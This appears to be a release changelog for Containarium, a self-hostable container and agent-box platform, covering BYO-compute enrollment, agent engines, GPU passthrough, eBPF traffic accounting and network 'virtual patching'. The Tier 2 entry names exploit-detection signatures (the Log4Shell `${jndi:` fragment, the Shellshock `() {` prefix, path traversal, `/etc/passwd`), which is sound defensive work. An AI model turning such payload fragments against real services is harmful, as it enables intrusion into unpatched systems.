- **BYOC driver-token auto-refresh (#557).** A host enrolled with `cloud enroll`
  now keeps itself cloud-drivable past the 30-day token-expiry cap with no manual
  re-enroll. `cloud enroll` records the JWT-secret path in `cloud.yaml`
  (`jwt_secret_file`); the daemon's actuation client then re-mints a fresh admin
  driver token every ~20 days (⅔ of the cap) and pushes it to the cloud over the
  existing `ReportHostStatus` channel (new optional `driver_token` field). The
  cloud reseals and overwrites its stored credential, so it never expires.
  Best-effort: a missed cycle leaves ~10 days of runway. Hosts enrolled with
  `--no-driver-token` are unaffected.
- **Gemini engine for the in-box agent loop (`agent-runtime`).** A third
  pluggable engine alongside Claude and Codex, selected with
  `CONTAINARIUM_AGENT_ENGINE=gemini`. It drives the loop with the Google Gen AI
  SDK (`@google/genai`): `agent-box` is spawned as an MCP stdio server and
  handed to the SDK via `mcpToTool()`, with automatic function calling running
  the tool-use loop (capped at `maxTurns`). Auth via `GEMINI_API_KEY` /
  `GOOGLE_API_KEY`; default model `gemini-2.5-flash` — a cheap, fast model that
  makes it a budget-friendly way to exercise the agent mechanism end-to-end. The
  daemon's default agent egress now also allows
  `generativelanguage.googleapis.com` so an armed (ENFORCE) network policy
  doesn't strand a Gemini agent.

## [0.33.0] - 2026-06-19

### Added

- **`DeployRecipeRequest.async` — run a recipe's `post_start` in the background.**
  When set, `DeployRecipe` returns as soon as the container is created (state
  `CREATING`) instead of blocking until `post_start` finishes, then runs
  `post_start` + the port expose on a detached context. This is needed when a
  recipe is deployed over a connection with a request/idle timeout shorter than
  the work — e.g. a control plane reaching a BYOC host through the sentinel
  peer-proxy: a recipe that pulls a multi-GB image (like `agent-workspace`'s
  OpenHands) can exceed that timeout, and a synchronous deploy would be cut
  mid-pull (`EOF`), leaving the box half-provisioned. The CLI leaves `async`
  false so a human still sees `post_start`'s result inline. The box becomes
  fully functional once the background `post_start` completes; poll the
  container / its workspace access for readiness. Additive proto field
  (`async = 9`); existing callers are unaffected.

## [0.32.0] - 2026-06-18

### Added

- **`DeployRecipeRequest` now carries `labels`, forwarded to the provisioned
  container.** A recipe-deployed box is now labeled like a plain
  `CreateContainer` (the `deploy()` body forwards `req.Labels` into the inner
  `CreateContainerRequest`). Without this, a control plane that attributes
  containers to a tenant/org by label (e.g. the cloud's `cloud_org_id`
  filter) could not see a recipe-deployed box — so it couldn't front
  `deploy_recipe` for the `agent-workspace` recipe. Additive proto field
  (`labels = 8`); existing callers are unaffected.

- **`agent-workspace` recipe — a hosted web chat workspace in a box.** A new
  built-in recipe runs OpenHands ("Agent Canvas") inside an always-on box: a
  browser chat UI with live preview and multiple persisted conversations, all
  stored in the box (`/opt/openhands-state`). The model provider + API key are
  set in the workspace UI (Anthropic, OpenAI/Codex, Gemini, or any LiteLLM
  model). Auth lives in the box — an in-box reverse proxy fronts the app with
  HTTP basic auth plus a `SameSite=None` session cookie it issues, so the
  console can embed the workspace in an iframe and authenticate it without a
  prompt. New `RecipeService.GetWorkspaceAccess` RPC
  (`GET /v1/recipes/workspace/{name}/access`) + `containarium recipe
  workspace-access` CLI return the zero-click bootstrap URL, and a `web-ui`
  "Workspace" tab embeds the workspace (with a "Model setup" deep-link to the
  provider settings). The recipe takes a required `auth_password` parameter
  (secrets-based delivery is a tracked follow-up). See
  `docs/AGENT-WORKSPACE-SPIKE.md` and `docs/PRD-HOSTED-AGENT-WORKSPACE.md`.

### Fixed

- **Daemon unit `ReadWritePaths` now covers the doctor's required-writable set,
  so a freshly-installed host no longer boots DEGRADED.** With
  `ProtectSystem=strict`, every path the daemon's capability self-check
  (`hostcheck.DaemonWritablePaths`) requires writable must be in the unit's
  `ReadWritePaths` — otherwise the path is read-only to the daemon and the
  self-check fails. The shipped units omitted `/var/log` (which `useradd`
  touches via `/var/log/lastlog` — the "second capability trap") and, in the
  Terraform startup scripts, `/etc/containarium` + `/opt/containarium`. Fixed in
  all four unit sources (`containarium service install`, `scripts/containarium.service`,
  and both `terraform/.../startup-spot.sh`); a new test ties the generated unit's
  `ReadWritePaths` to `hostcheck.DaemonWritablePaths` so they can't drift again.
  Existing hosts heal on the next unit redeploy (or a drop-in adding the missing
  paths + `daemon-reload` + daemon restart).

## [0.31.2] - 2026-06-17

### Added

- **REST transport for the cloud actuation client.** The host-side actuation
  channel (`internal/cloud`) now speaks to a control plane that fronts its API
  as REST/grpc-gateway only — like the managed cloud, where native gRPC over
  :443 returns `403 text/html`. An `http(s)://` control-plane address selects
  the REST transport, which speaks the same actuation RPCs over their gateway
  mappings (`POST /v1/actuation/{heartbeat,status,enroll}`) and carries the host
  bearer as the `Grpc-Metadata-Host-Bearer` header. Without this, a BYO-compute
  host enrolled against a REST-only control plane could not heartbeat or report
  its capability — so its capacity showed "unknown" in the operator view and the
  host-sweeper treated it as stranded. `WatchAssignments` (server-streaming) is
  gRPC-only; a BYOC host on a REST control plane is push-driven (the cloud drives
  it via the sentinel peer-proxy), so REST mode runs heartbeat + status only and
  skips the assignment-watch loop. (#722)

## [0.31.1] - 2026-06-17

### Added

- **`containarium cloud enroll` mints + sends a BYOC driver token.** The
  self-service BYO-compute flow now hands the cloud everything it needs to place
  tenant workloads on this host: the host mints an admin JWT with its OWN
  `/etc/containarium/jwt.secret` (`--jwt-secret-file`, default
  `/etc/containarium/jwt.secret`) and sends it as `EnrollHostRequest.driver_token`,
  plus its `pool join` spot-id as `oss_backend_id` (`--oss-backend-id`). The
  cloud seals the token and replays it to drive this host through the sentinel
  peer-proxy. Best-effort: an unreadable secret warns and enrolls without a
  token (`--no-driver-token` to skip); the token is short-lived (re-run to
  rotate). Companion to Containarium-cloud's BYOC stack. (cloud #554)

## [0.31.0] - 2026-06-17

An experimental **Kubernetes backend**: run an agent box as a pod in a cluster
you already operate, reached over SSH exactly like an LXC box — same `agent-box`
stdio MCP contract, no kube-apiserver token in the agent's hands. Gated behind
the `k8s` build tag, so the default daemon is unchanged.

### Added

- **Experimental Kubernetes backend (`//go:build k8s`).** Run an agent box as a
  pod in a Kubernetes cluster you operate, reached over SSH exactly like an LXC
  box — same `agent-box` stdio MCP contract, no kube-apiserver token in the
  agent's hands. The daemon reconciles a per-tenant namespace + StatefulSet +
  headless Service + default-deny NetworkPolicy, runs the box as a non-root,
  drop-ALL, seccomp-`RuntimeDefault` (`restricted` Pod Security) pod, and
  programs the sshpiper gateway (the `Pipe` CRD) so `ssh <tenant>@<gateway>`
  routes to the right box. Both SSH hops are key-authenticated (client→gateway
  by the agent's key, gateway→box by an upstream key) and the box's host keys
  are pinned via `known_hosts_data`. `client-go` is isolated behind the `k8s`
  build tag, so the default daemon links none of it. Ships the
  `ghcr.io/footprintai/containarium-agent-box` image (rootless dropbear +
  agent-box) plus `deploy/k8s/sshpiper/` manifests + runbook. Validated
  end-to-end on `kind`. See `docs/K8S-AGENT-BOX-RUNTIME-DESIGN.md`. (#704–#715)

## [0.30.0] - 2026-06-16

BYO-compute, end to end: an enrolled host now reports itself to the cloud, so
it shows up live in the cloud fleet view with real specs + health. The OSS half
of the host→cloud report path (pairs with Containarium-cloud's actuation RPCs).

### Added

- **`containarium cloud enroll`.** Self-service host enrollment for BYO-compute:
  redeems a single-use join token against the control plane (`EnrollHost`),
  registers the host, and writes `~/.containarium/cloud.yaml`. Distinct from the
  sysadmin `cloud login` flow — the token from the cloud's "Add compute"
  one-liner doubles as the host's durable bearer. (#694)
- **Actuation status-report loop.** When enrolled, the daemon's actuation client
  periodically reports its self-measured capability profile + `doctor`
  self-check to the cloud (`ReportHostStatus`), so the fleet view shows live
  CONNECTED/DEGRADED status. The profile covers agent version, CPU cores,
  total/available RAM (`/proc/meminfo`), disk (`statfs`), and GPU (count +
  `nvidia-smi` model). (#694, #697)
- **`doctor` self-check in the report.** The capability checks (running-as-root,
  caps, writable paths, live `useradd` probe) were extracted to a shared
  `internal/hostcheck` package so the daemon's report includes them — surfacing
  a capability-trapped host as DEGRADED in the fleet view, not just at first
  container create. (#695)

## [0.29.0] - 2026-06-15

Per-tenant BYO-compute: turn your own spare hosts into a pool and schedule your
own workloads across them — no cross-tenant sharing, data stays on your hosts.

### Added

- **`containarium pool` commands.** `pool list` (pool members + health),
  `pool join` (turnkey one-command host onboarding — writes the canonical
  hardened daemon unit + a `--pool` drop-in + the tunnel unit and starts them;
  idempotent, root-gated, `--dry-run`), and `pool leave` (stop the tunnel /
  deregister from the sentinel, remove the pool config, return the daemon to
  standalone). Replaces the manual `install-lab-*.sh` ritual. (#690, #692)
- **`containarium doctor` capability self-check.** The deploy-contract preflight
  that catches the "capability trap" — a systemd unit that looks fine but whose
  caps/`ReadWritePaths` silently break `useradd`, so the daemon only fails on the
  first container create. Checks uid, effective caps, writable paths (incl.
  `/var/log`), and a live `useradd`/`userdel` probe. Runs at daemon startup
  (loud, non-fatal warning) and gates `pool join`. (#691)
- **Backend capacity primitives.** Advertise/withdraw a backend's spare
  scheduling headroom, a capability profile + micro-benchmark recorded at join,
  a bounded graceful drain when headroom is withdrawn, and a signed
  self-measurement emitted on a heartbeat for control-plane integrity. (#684)

### Changed

- Dependency bumps: `actions/setup-node` 4→6; `golang.org/x/{term,sys,crypto}`;
  `google.golang.org/api`. (#685–#689)

## [0.28.0] - 2026-06-14

Multi-GPU passthrough per container, and **target-aware clients** — the MCP and
CLI now distinguish the hosted control plane from a self-hosted daemon and
refuse host-level operations client-side instead of round-tripping to an opaque
error.

### Added

- **Multi-GPU passthrough per container.** A container can now be created with more than one GPU attached. `containarium create` takes a repeatable/comma-separated `--gpu` flag (`--gpu 0 --gpu 1` or `--gpu 0,1`), each entry an index or PCI address; every device is resolved to a stable PCI address at create time (same kernel-upgrade-safe pinning as the single-GPU path) and attached as a distinct Incus device (`gpu`, `gpu1`, `gpu2`, …). A GPU requested twice (same resolved PCI) is rejected. The proto contract gains `repeated string gpus` on `CreateContainerRequest`/`ResourceLimits` and `repeated string gpu_devices` on `Container`. The single-GPU device name stays `gpu`, so existing single-GPU containers are byte-identical. Surfaced through the gRPC + HTTP clients, and the platform MCP `create_container` tool gains a `gpus` array argument. Read-back (`list`/`get`) reports all attached GPUs (`gpu_devices`), sorted for stable output. (#673)
- **Target-classified MCP backend.** The platform MCP picks its backend from the credential: a hosted-control-plane API token (`ctnr_…`) selects a cloud backend where host-level tools (`get_system_info`, `check_for_updates`, `upgrade_backend`, `debug_container`) report a clear "not available on the hosted control plane" client-side instead of an opaque error; a JWT / daemon credential keeps the full surface. (#676)
- **Target-aware CLI host-level commands.** `info` (system info), `debug`, `backends upgrade`, and `backends versions` refuse client-side with a clear message when pointed at the hosted control plane, mirroring the MCP. The classifier (`ctnr_` token prefix, or the cached per-server access model) is shared via `credentials.IsCloudToken`. Local and self-hosted-daemon targets are unaffected. (#678)

### Changed

- **Dropped the deprecated singular `gpu` request field.** The server now reads only the repeated `gpus`; a client sending only the old singular `gpu` no longer gets GPU passthrough (`gpus` is the only supported shape). This also fixes a latent bug where a multi-GPU create routed to a peer backend silently lost its GPUs. (#677)

## [0.27.0] - 2026-06-13

eBPF virtual patching (Tier 1) + the agent-skills Phase 4 box-assembly fixes
that make the in-box loop provision end-to-end.

### Added

- **eBPF virtual patching — Tier 3 PR-3 (coraza-caddy ingress WAF).** Optional WAF-grade inspection of north-south HTTP ingress via the [Coraza](https://github.com/corazawaf/coraza) WAF as a Caddy plugin — running the OWASP CRS where Caddy has already terminated TLS and parsed the request (the cases the in-kernel tiers can't reach: TLS, multi-segment, vendor rule sets). The custom Caddy build gains `--with github.com/corazawaf/coraza-caddy/v2` **only when WAF is opted into** (the daemon's own dependency surface is untouched — Coraza lives in the Caddy build, not the daemon's `go.mod`), and a `waf` handler is prepended to ingress routes' handler chains so it inspects before `reverse_proxy`. **Off by default** (`CONTAINARIUM_WAF_INGRESS=1`); `SecRuleEngine` runs in `DetectionOnly` (observe + log) unless `CONTAINARIUM_NETWORK_POLICY_ENFORCE=1` arms blocking — and with WAF off, programmed routes are byte-identical to before. Covers **ingress only** — east-west (container↔container) is the standalone TPROXY proxy's job (#667). The custom-Caddy build + deploy + Log4Shell validation are operator steps; pure-Go layers (build-arg gating, handler JSON, route injection) are unit-tested. Design + runbook: `docs/security/VIRTUAL-PATCHING-TIER3-INGRESS-WAF.md`, engine choice in `TIER3-WAF-ENGINE-DECISION.md`. #662 (epic #659).
- **eBPF virtual patching — Tier 3 PR-2 (userspace inspection seam).** The steering proxy now inspects steered connections before forwarding: a pluggable `Inspector` reads and **reassembles the request head across TCP segments**, and — armed — returns a `403` instead of forwarding the exploit (observe-only otherwise; both audit `network_policy.waf_block` naming the matched rule). The reference `BuiltinInspector` substring-matches the curated cleartext signatures over the reassembled head — already beyond Tier 2's reach (the in-kernel scan only ever sees a single packet, so a signature split across segments evades it), with **no new dependency**. A real WAF engine (Coraza + the OWASP CRS) is a drop-in behind the same `Inspector` interface, deliberately deferred so adding it to the dependency surface is an explicit decision (likely a `waf` build tag). Enabled with `CONTAINARIUM_WAF_INSPECT=1` on top of `CONTAINARIUM_WAF_TPROXY_ADDR`; blocks only when `CONTAINARIUM_NETWORK_POLICY_ENFORCE=1` (same arm as the kernel tiers). Design: `docs/security/VIRTUAL-PATCHING-TIER3.md`. #662 (epic #659).
- **eBPF virtual patching — Tier 3 PR-1 (WAF steering skeleton).** Groundwork for the userspace-WAF tier (#662): a transparent steering proxy (`internal/waf`) that accepts TPROXY-steered connections, recovers each one's original destination (via an `IP_TRANSPARENT` listener — the kernel sets the accepted socket's local address to the original dst), and forwards bytes both ways. **Forward-only — no WAF inspection yet** (Coraza lands in PR-2); this PR de-risks the steer→recover→forward path. Off by default (only starts when `CONTAINARIUM_WAF_TPROXY_ADDR` is set, and steering needs an operator-applied nft TPROXY rule — see `experimental/waf/validate-tproxy-steering.sh`, which validates the whole path inside a throwaway network namespace so it never touches a live host's networking). Linux-only at runtime (compiles everywhere; the bind errors off-Linux). Backend capability already confirmed (kernel 6.8: `nft_tproxy` + `bpf_sk_assign` present, daemon has `CAP_NET_ADMIN`). Design: `docs/security/VIRTUAL-PATCHING-TIER3.md`. #662 (epic #659).
- **Auto-quarantine on malware detection (scanner → virtual-patch).** When the ClamAV scanner finds malware in a container, the daemon adds a deny-all-egress rule to that container's tenant — a network quarantine that stops a compromised container exfiltrating or calling out — and releases it automatically when the container next scans clean. Off by default (`CONTAINARIUM_SECURITY_AUTO_QUARANTINE=1`); the quarantine only *drops* traffic when the network-policy BPF enforcer is also armed (it's recorded as a deny rule either way). Safe against operator rules (the quarantine rule is note-marked; release removes only it, never an operator's own `0.0.0.0/0` deny) and self-healing (a 24h expiry backstop, refreshed each infected scan). This is the honest realization of the virtual-patching epic's "scanner → virtual-patch" capstone (#659): ClamAV's infected/clean verdict maps cleanly onto the Tier 1 deny rules, whereas Trivy package CVEs (a vulnerability *inside* a container, with no network endpoint to block) are deliberately **not** wired — see `docs/security/AUTO-QUARANTINE.md`. Caveat: deny rules are per-tenant, so quarantine blocks all of a tenant's containers' egress (containment over availability). #659.
- **eBPF virtual patching — Tier 2 (cleartext exploit-signature scanning).** The eBPF program now scans the **inbound** payload of a container's TCP connections (the veth TC_EGRESS / container-receive direction) for a curated set of cleartext exploit signatures — Log4Shell `${jndi:`, Shellshock `() {`, Spring4Shell, path-traversal, `/etc/passwd` — and drops the packet before it reaches a vulnerable service, the WAF/IPS form of virtual patching. In-kernel scan via a single `bpf_loop` over a `(signature × offset)` space with a per-CPU scratch buffer and tiered constant-size payload loads (the verifier-feasible shape, validated on a Linux backend at kernel 6.8). Matches audit as `network_policy.signature_match` (naming the matched signature) and only **drop** under enforce mode; the per-packet scan cost is gated so it runs only when enabled. **Three independent opt-ins:** `CONTAINARIUM_NETWORK_POLICY_BPF_OBJECT` (load), `CONTAINARIUM_NETWORK_POLICY_SIGNATURES=1` (scan), `CONTAINARIUM_NETWORK_POLICY_ENFORCE=1` (drop). **Best-effort by construction, not a WAF:** single packet (no TCP reassembly → segment-split evasion), cleartext only (TLS is opaque), first 256 payload bytes only — the WAF-grade path is Tier 3 (#662). Operators can also manage their own **global signatures** with `containarium network-policy signature add/rm/list` (e.g. `signature add CVE-2024-1234 --pattern '<bytes>'`) — fleet-wide patterns that augment the built-in set, persisted (`network_policy_signatures` table) and picked up on the reconcile loop; each gets a stable id in a reserved range so an audit match unambiguously names its source. Design + runbook: `docs/security/VIRTUAL-PATCHING-TIER2.md`. #661 (epic #659).
- **eBPF virtual patching — Tier 1 (L3/L4 deny rules).** A network policy can now carry **deny rules** that block a tenant's egress to a destination CIDR (optionally scoped to a port/proto) **before** the egress allow-list is consulted — deny beats allow, the same way the cloud-metadata IP does. This "virtually patches" a known-vulnerable destination in-kernel, with zero downtime, until the real upstream fix ships; an optional `expires_at` makes the rule self-remove once the fix lands. Manage them with `containarium network-policy patch add/rm/list` (e.g. `patch add <tenant> --cidr 1.2.3.4/32 --port 6379 --proto tcp --note CVE-… --expires 2026-07-01T00:00:00Z`); `list` shows a `PATCHES` column. Deny rules are persisted alongside the allow-policy (a `deny_rules` JSONB column) and mutated atomically server-side, so concurrent edits can't lose updates and `network-policy set` (which manages only the allow-policy) preserves them without a client round-trip. Denied flows audit as `network_policy.virtual_patch`, and — like the rest of the policy — only **drop** when enforcement is armed (`CONTAINARIUM_NETWORK_POLICY_ENFORCE=1`); otherwise they are observed and audited. Off entirely unless `CONTAINARIUM_NETWORK_POLICY_BPF_OBJECT` is set. There is at most one deny rule per `(tenant, CIDR)` — the kernel `deny_cidr` LPM map is keyed by CIDR, so block a whole host with `--port 0` (any). Kernel verifier acceptance of the new map + deny-first branch validated on a Linux backend (kernel 6.8, TCX); the end-to-end armed-drop path rides the normal backend upgrade cycle. Design + runbook: `docs/security/VIRTUAL-PATCHING-DESIGN.md`. First tier of the virtual-patching epic (#659); #660. Tiers 2–3 (cleartext signature match, userspace WAF steering) are designed (#661, #662).

### Fixed

- **Agent-skill boxes now assemble the in-box loop.** The `agent-runtime` recipe's `post_start` pulls `install-agent-runtime.sh` + the `agent-box`/`agent-runtime-bundle` artifacts from `…/<release>/…`, where `<release>` is the param the daemon passes — `version.GetVersion()`. But that's the **bare** semver (`0.26.6`; the release workflow builds with `VERSION=${tag#v}`), while the git tag/release is `v`-prefixed (`v0.26.6`), so every URL 404'd and the best-effort assembly silently skipped — agent boxes came up without `agent-runtime`/`agent-box`, and `agent run` fell back to an empty artifact regardless of provider key. The daemon now passes the `v`-prefixed tag (#668).
- **Agent-skill runs are now idempotent.** `provisionSkillBox` always went through the recipe deploy path, whose `CreateContainer` errors `already exists` on a box that's already provisioned — so any re-run (the normal `run → set key → run again` flow, or a crew re-driving its members) failed with `code=Internal`. An existing box is now reused (token re-minted, seed re-applied, policy re-applied; started first if stopped) (#669).
- **MCP container connection path is discoverable to agents** (#658, #663).

## [0.26.6] - 2026-06-12

Network-policy reconcile + egress fixes (hardening for eBPF traffic accounting).

### Fixed

- **Network-policy reconcile no longer hammers Incus.** The enforcer's reconcile loop did an `incus` inspect (`GetRawInstance`) for **every** container **every 10s** to resolve its veth — which could wedge `incusd` on busy or resource-constrained hosts (observed taking down container listing on a host running ~38 containers). Reconcile now caches the container→veth mapping and resolves the ifindex with a cheap local netlink lookup, re-inspecting only when a container starts/restarts (#654, #655).
- **Creating a network policy with no egress domains no longer 500s.** `egress_cidrs`/`egress_domains` are `TEXT[] NOT NULL`; a nil slice was encoded as SQL `NULL` and violated the constraint, so a domains-less policy (e.g. `--mode log_only --egress-cidr 0.0.0.0/0`) failed with SQLSTATE 23502. Nil arrays are now coerced to `'{}'` (#653).
- **Idle-flow reaper:** guarded the `int64`→`uint64` casts (gosec G115) in the #632 reaper path (#656).

## [0.26.5] - 2026-06-12

eBPF traffic history + signed external catalogs.

### Added

- **eBPF traffic-flow accounting completed (traffic-view follow-ups).** The eBPF per-flow path now captures the **reply direction** via a second veth-egress hook, so the traffic view shows `bytes_received`/`packets_received`, not just sent (#631). Closed flows are **persisted to history** by an idle-age reaper — a flow with no packets for `flowIdleTimeout` (2 min) is written to `traffic_connections` and forgotten — so `containarium traffic history` and aggregates light up on docker-in-LXC backends where conntrack attribution fails, without waiting for LRU eviction (#632). Where both conntrack and eBPF observe a flow, **cross-source dedup** keeps a single logical history row per container so byte sums don't double-count (#643). Gated behind `CONTAINARIUM_NETWORK_POLICY_BPF_OBJECT` (off by default). Hardware-validated on a Linux backend (kernel 6.8, TCX).
- **Optional signed external skill/crew catalogs.** An opt-in provenance check on `Manager.LoadDir`: with `CONTAINARIUM_CATALOG_REQUIRE_SIGNED=1` and `CONTAINARIUM_CATALOG_TRUSTED_PUBKEYS` pointing at a trusted-key file, each external `*.yaml` catalog must carry a valid detached ed25519 signature (`foo.yaml.sig`) before it's merged; a missing or bad signature fails that load. Off by default (self-authored catalogs load unsigned, as before) and offline-verifiable for air-gapped installs (#648).

### Fixed

- **deploy-binary:** systemd unit names are now parameterized and the empty-`PEERS` unbound-variable error is fixed (#647).

## [0.26.4] - 2026-06-10

Traffic CLI + login UX fixes.

### Added

- **`containarium traffic` CLI** — `connections`, `summary`, and `history` subcommands over the platform daemon's TrafficService (the same data the webui traffic view shows, now scriptable). Supports `--format table|json` and the usual `--protocol`/`--dest-ip`/`--limit` filters; resolves the server + token from your login like `ssh`/`connect`. (#640)

### Changed

- **Cloud uses the API token for box access; no SSH-key prompt.** On the hosted cloud, box access is via the login token (`containarium connect`), so login no longer offers to register a personal SSH key. Self-hosted (OSS) keeps the SSH-key flow. The access model is learned per server (preferring a server-declared signal, falling back to a host heuristic) and cached in the credentials file. `--with-ssh-setup` still forces key registration. (#637, #638)

### Fixed

- **`containarium login` no longer fails with "device_name must be 1-64 chars".** The auto-generated device name (`<user>@<host>`) contained `@`, outside the cloud's allowed charset, so every default login 400'd; the default is now sanitized to the allowed set and clamped to 64 chars. An explicit `--device-name` is unchanged. (#634)
- **Login shows your real identity instead of "unknown user."** The user email is recovered from the access token's JWT claims (the CLI-session response doesn't carry it) and persisted for `whoami`. (#636)
- **A re-registered SSH key on repeat login is reported as success, not a 409 warning.** (#636)

## [0.26.3] - 2026-06-10

eBPF-sourced network usage.

### Added

- **Per-container network usage (src/dst IP + bytes) from eBPF.** Network traffic is now sourced from a per-veth eBPF program, giving accurate per-container ingress/egress byte accounting with source/destination IPs. (#628)
- **Release binaries embed the compiled BPF object.** The eBPF object is embedded at build time, so release binaries ship it directly — no clang/BPF toolchain required on the backend host to run the traffic collector. (#629)

## [0.26.2] - 2026-06-09

Native Windows CLI client.

### Added

- **Windows (`windows/amd64`) CLI build + release artifact** (`containarium-windows-amd64.exe`). Windows users can now run the `containarium` CLI natively instead of only via WSL. The binary is **client-only**: the `daemon`/`sentinel`/`tunnel` subcommands and the direct-DB / host-admin commands (which depend on Linux facilities — incus/LXC, eBPF, netlink, iptables) are gated `//go:build !windows`, so the Windows binary exposes the remote-client commands (`create`/`list`/`ssh`/`info`/`connect`/…) that talk to a daemon over gRPC/HTTP. linux/macOS builds are unchanged (full binary, daemon included). (#624)

## [0.26.1] - 2026-06-09

Wake-on-SSH fix. The v0.26.0 implementation never fired in the real
topology; this reworks it to the correct design.

### Fixed

- **Wake-on-SSH now actually wakes a slept box.** In v0.26.0 the wake was a sentinel-side proxy that probed sshpiper's upstream to decide whether to wake — but that upstream is an always-on backend SSH router (not the box's sshd), so the probe always succeeded and the wake never fired (#593). The wake now lives in the daemon-local SSH router (`containarium-shell`) where the box identity, state, and start capability already are: a non-running box is started, its `last_started_at`/`stopped_at` bookkeeping is stamped (autosleep anti-thrash + two-phase-reaping reset), and the session waits (bounded) for the box to be ready before proceeding. The v0.26.0 sentinel/daemon machinery (the `ssh-wake-proxy` subcommand, keysync wake-port routing, the daemon `/ssh-wake` endpoint, and the sentinel systemd unit) is removed — sentinels need no changes for wake-on-SSH, which also removes an SSH-path upgrade hazard. (#539, #593)

## [0.26.0] - 2026-06-09

Transparent wake-on-SSH, plus the first request-rate observability plane.
`ssh` to an auto-slept box now starts it on the inbound connection — parity
with wake-on-HTTP — and a new metrics plane surfaces per-container request
rate and egress fan-out, with alerting on crawler-style abuse. Release
binaries now stamp their version from the git tag.

### Added

- **Wake-on-SSH** — an inbound SSH connection to an auto-slept box now transparently starts it, waits for sshd to be dial-ready, then proxies through, exactly like wake-on-HTTP. SSH reaches a box via the external sshpiper, which has no per-connection pre-dial hook, so the interception is a thin sentinel-side wake-proxy (`containarium ssh-wake-proxy`, its own systemd unit) that sshpiper routes upstream through — sshpiper's `authorized_keys` auth and per-user routing stay untouched. The daemon gains `WakeForSSH` and an HMAC-gated `POST /ssh-wake` (same sentinel channel as `/authorized-keys`). Idle-clock reset and the anti-thrash window are inherited from the existing start path. (#539)
- **Request-rate metrics plane (slice 1)** — design + first slice of a per-container request-rate observability plane. (#231)
- **Egress fan-out detection** — a metric flagging crawler-style egress fan-out (an abuse signal), plus vmalert rules that alert on it. (#553, #554)
- **Per-container metrics labeled with `cloud_container_id`** — per-container metrics now carry the cloud container UUID label so the control plane's queries can join on it. (#550, #231)

### Fixed

- **Release binaries stamp the tag version** — `make build-release` injects the version from the git tag via ldflags, so a released binary reports its real version instead of a possibly-stale committed constant; `version.go`'s value is now just the dev-build fallback. (#549)

## [0.25.0] - 2026-06-08

Fleet hygiene + delete protection. `containarium prune` bulk-cleans leaked
boxes; first-class `protect`/`unprotect` verbs (and a `SetContainerDeletePolicy`
RPC) keep a persistent runner from being swept by an automated reap; and the
container read API now surfaces the full idle→stop→delete lifecycle. The `ttl`
verbs finally reach the daemon, closing the failed-CI debug-box leak.

### Added

- **`containarium prune`** — bulk-delete containers matching a filter, for fleet cleanup (reaping piles of leaked/finished ephemeral boxes one command instead of one-by-one). Filters combine with AND: `--state running|stopped`, `--name-contains`, `--older-than <dur>`, `--label key=value` (repeatable). Safeguards: at least one filter required (no accidental delete-all), core platform containers are never eligible, the matching set is listed before anything happens, and deletion needs confirmation (`--yes` to skip, `--dry-run` to preview). Composes the existing list + delete surface, so it works against the OSS daemon and Containarium Cloud alike. (cloud #264)
- **`Container.stopped_at` + `Container.delete_after_stopped_seconds`** — the container read API (`GetContainer`/`ListContainers`) now reports the two-phase reaping status (#525) alongside `ttl_expires_at` and `auto_sleep_enabled`, so a reader sees the *full* lifecycle (where a box is in idle→stop→delete) without host access. Read from the Incus config the daemon stamps; `stopped_at` is omitted while the box runs. Completes the read-side of the box-lifecycle model for the fleet-hygiene view (cloud #264). (#525)
- **Delete-policy protection for `--podman`/runner boxes** — a box marked `user.containarium.delete_policy=protected` is now skipped by every automated/bulk deletion path: the `ttlsweeper` auto-reap and `containarium prune`. So a "clean up leaked boxes" sweep can no longer take out a persistent, registered runner; removing a protected box takes a deliberate single-box `containarium delete`. (cloud #284)
- **`containarium protect` / `containarium unprotect`** — first-class CLI verbs to set/clear that delete protection, replacing the manual `incus config set <box> user.containarium.delete_policy protected` workaround. Backed by a new `SetContainerDeletePolicy` RPC (`POST /v1/containers/{name}/delete-policy`) and a `delete_policy` enum field on the `Container` message, so the policy is settable via gRPC/REST/MCP and surfaced on every list/get read path — not just inspectable on the host. A daemon too old to implement the RPC degrades to a friendly no-op (gRPC `Unimplemented` / HTTP 404). (cloud #284)
- **Metrics attribution carries `cloud_container_id`** — the OTLP collector's `container_ips.json` source-IP map now records each box's cloud container UUID alongside the local name, so when the `source.ip → container.id` join lands it can stamp the label the cloud control plane's metrics queries select on (rather than only the local container name). (cloud #231/#264-A)

### Fixed

- **gRPC `ListContainers` now returns labels** — the gRPC client dropped the `labels` map when converting the response, so label-based filtering (e.g. `containarium prune --label`) saw no labels over gRPC. HTTP already carried them.
- **`containarium ttl set / get / unset` now reach the daemon** — the verbs were client-side stubs that returned a synthetic "not implemented" (and surfaced as HTTP 404 over REST), so the containarium-run *keep-on-failure* path never stamped a TTL and failed-CI debug boxes leaked until deleted by hand. `set`/`unset` now call the real `SetContainerTTL` RPC (unset = duration 0); `get` reads `ttl_expires_at` off `GetContainer`. A daemon too old to implement it still degrades to a friendly no-op (gRPC `Unimplemented` / HTTP 404 mapped to it). (cloud #264)
- **core-caddy survives recreate (stable IP)** — the `--app-hosting` edge container's IP was hard-coded into the split-horizon dnsmasq record (and a host DNAT rule) with no reconciler, so every core-caddy recreate stranded them and internal clients resolved platform hostnames to a dead IP. The daemon now assigns core-caddy a deterministic static IP high in the bridge subnet at creation, so a daemon-driven recreate reuses it and those references stay valid. (cloud #240)

### Dependencies

- Bump `github.com/jackc/pgx/v5` 5.9.2 → 5.10.0 and `google.golang.org/api` 0.282.0 → 0.283.0. (#537, #538)

## [0.24.0] - 2026-06-07

Box lifecycle: the full default-sleep → default-dead model (#522). Every box
can be born with a death date and a stop timer; idle boxes free CPU/RAM, then
disk, with no manual cleanup and without ever reaping a box someone is actively
debugging. Plus sentinel preemption/recovery alerting.

### Added

- **Sentinel preemption/recovery alerting** — the sentinel emits webhook
  notifications and a `/metrics` endpoint on backend preemption + recovery, so
  an outage is observable instead of silent. (#514)
- **Birth TTL — `containarium create --ttl <dur>`** — a box can be born with a
  death date. `CreateContainer` accepts an optional `ttl_seconds`; the daemon
  stamps `ttl_expires_at` atomically at create time (same persistence + 7-day
  cap as `ttl set`), so the `ttlsweeper` reaps the box even if the client dies
  the instant after create — no separate `ttl set` call to forget. Closes the
  leak window where an ephemeral/CI box runs forever because its TTL was never
  set. If the TTL can't be stamped the box is deleted rather than left to leak
  (default-dead). (#523)
- **Birth idle-stop — `containarium create --idle-stop <dur>`** — a box can be
  born with its auto-sleep (idle→stop) timer, not just its delete timer.
  `CreateContainer` accepts an optional `idle_stop_minutes`; the daemon enables
  auto-sleep at create with that idle threshold (same persistence as
  `toggle_auto_sleep`), so a crashed/cancelled job still releases CPU/RAM (disk
